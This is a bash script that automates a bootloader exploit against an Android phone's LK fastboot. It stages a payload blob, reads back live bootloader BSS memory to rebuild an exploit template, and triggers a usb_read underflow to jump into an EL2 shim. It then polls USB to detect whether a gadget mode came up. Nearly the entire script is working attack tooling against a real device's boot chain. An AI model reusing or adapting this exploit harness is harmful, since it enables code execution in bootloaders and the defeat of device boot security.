#!/bin/bash
# kl4-fresh-template-boot.sh <blob> [poll-seconds]
#
# Like kl4-boot-blob.sh, but rebuilds the underflow template from the LIVE
# BSS of this fastboot session instead of the Dec 2 snapshot (tmpl1.bin).
#
# Why: the exploit replays 0x9F148400..0x9F2D1940 (live bootloader BSS,
# including the USB controller struct) and then patches three pointers. A
# stale snapshot only works if today's BSS happens to match it closely
# enough, which is why the jump sometimes misses. oem pull can read the same
# region back, so the template is regenerated per session.
#
# Read-only with respect to storage: stage is a DRAM download, the pull is a
# read, the jump is the usb_read underflow.
set -u -o pipefail

ROOT=/home/logisiteau/pop9-work
ADB=/home/logisiteau/Android/Sdk/platform-tools/adb
FB=/home/logisiteau/Android/Sdk/platform-tools/fastboot
EV=$ROOT/re/lk-audit/evidence
LOGD=$ROOT/logs
BASE=0x9F148400
SIZE=0x18D540

if [ $# -lt 1 ]; then echo "usage: $0 <blob> [poll-seconds]" >&2; exit 2; fi
case "$1" in
	/*) BLOB=$1 ;;
	*)  BLOB=$ROOT/$1 ;;
esac
POLL=${2:-120}
[ -s "$BLOB" ] || { echo "no such blob: $BLOB" >&2; exit 2; }

mkdir -p "$LOGD" "$ROOT/tmp"
STAMP=$(date +%Y%m%d-%H%M%S)
LOG=$LOGD/kl4-freshboot-$(basename "$BLOB" .blob)-$STAMP.log
TMPL=$ROOT/tmp/tmpl-live-$STAMP.bin
exec > >(tee -a "$LOG") 2>&1

t0=$(date +%s)
log() { echo "[+$(( $(date +%s) - t0 ))s] $*"; }
has() { lsusb -d "$1" >/dev/null 2>&1; }
usbstate() { lsusb | grep -oiE '18d1:[0-9a-f]{4}|1d6b:0104|1782:[0-9a-f]{4}' | tr '\n' ' '; }

SHIM=$ROOT/re/lk-audit/scratch/boot_el2_v2.bin
[ -s "$SHIM" ] || { log "missing shim $SHIM"; exit 2; }
log "blob $BLOB ($(stat -c%s "$BLOB") bytes)"
log "shim $SHIM"

# ---------- 1. reach LK fastboot ----------
if has 18d1:4ee0; then
	log "already in LK fastboot"
elif has 18d1:4ee8 || has 1782:4003; then
	log "Android present, rebooting to bootloader"
	timeout 15 "$ADB" reboot bootloader >/dev/null 2>&1
	sleep 5
else
	log "no phone on USB ($(usbstate))"
	exit 2
fi
for i in $(seq 1 30); do has 18d1:4ee0 && break; sleep 1; done
has 18d1:4ee0 || { log "LK fastboot never appeared ($(usbstate))"; exit 2; }
timeout 10 "$FB" getvar version >/dev/null 2>&1 || { log "fastboot endpoint dead"; exit 2; }

# ---------- 2. stage the blob ----------
log "staging"
python3 "$EV/fbstage.py" "$BLOB"
[ $? -eq 0 ] || { log "stage failed"; exit 3; }
log "staged"

# ---------- 3. pull the live BSS and build the template ----------
log "pulling live BSS $(printf '0x%X..0x%X' $BASE $((BASE + SIZE)))"
python3 "$EV/fbpull.py" "$(printf 'oem pull 0x%X++0x%X' $BASE $SIZE)" "$TMPL" 0 90
rc=$?
[ $rc -eq 0 ] && [ -s "$TMPL" ] || { log "live BSS pull failed rc=$rc"; exit 4; }
python3 - "$TMPL" "$SIZE" "$EV/tmpl1.bin" <<'PY'
import sys, struct
path, size, old = sys.argv[1], int(sys.argv[2], 0), sys.argv[3]
raw = open(path, 'rb').read()
hdr = 4 + 2 + len(format(size, 'x'))
if not raw.startswith(b'DATA0x'):
    raise SystemExit(f"{path}: does not start with DATA0x: {raw[:16]!r}")
if len(raw) < hdr + size:
    raise SystemExit(f"{path}: short: {len(raw)} < {hdr + size}")
live = raw[hdr:hdr + size]
print(f"live BSS: {len(raw)} bytes reply, using {len(live)} at header {hdr}")
try:
    ref = open(old, 'rb').read()
    rhdr = 4 + 2 + len(format(size, 'x'))
    rold = ref[rhdr:rhdr + size]
    diff = sum(1 for a, b in zip(live, rold) if a != b)
    print(f"diff vs Dec 2 tmpl1.bin: {diff} of {size} bytes ({100.0*diff/size:.1f}%)")
except FileNotFoundError:
    pass
for addr in (0x9F2D1908, 0x9F148800 + 16, 0x9F148840 + 32):
    off = addr - 0x9F148400
    print(f"  live qword @0x{addr:08x} = 0x{struct.unpack_from('<Q', live, off)[0]:016x}")
PY
[ $? -eq 0 ] || { log "template check failed"; exit 4; }

# ---------- 4. jump with the fresh template ----------
log "jumping (fresh template)"
( cd "$EV" && timeout 60 python3 fbrun.py --shell "$SHIM" --shell-addr 0x9F15F000 --template "$TMPL" )
log "fbrun rc=$?"

# ---------- 5. poll for the result ----------
mode=nothing
for i in $(seq 1 "$POLL"); do
	if has 1d6b:0104; then mode=gadget; log "GADGET at ${i}s"; break; fi
	if has 18d1:4ee8 || has 1782:4003; then mode=android; log "ANDROID at ${i}s"; break; fi
	if [ $((i % 15)) -eq 0 ]; then log "wait ${i}s: $(usbstate)"; fi
	sleep 1
done
log "RESULT=$mode"
case "$mode" in
	gadget)  exit 0 ;;
	android) exit 10 ;;
	*)       exit 12 ;;
esac
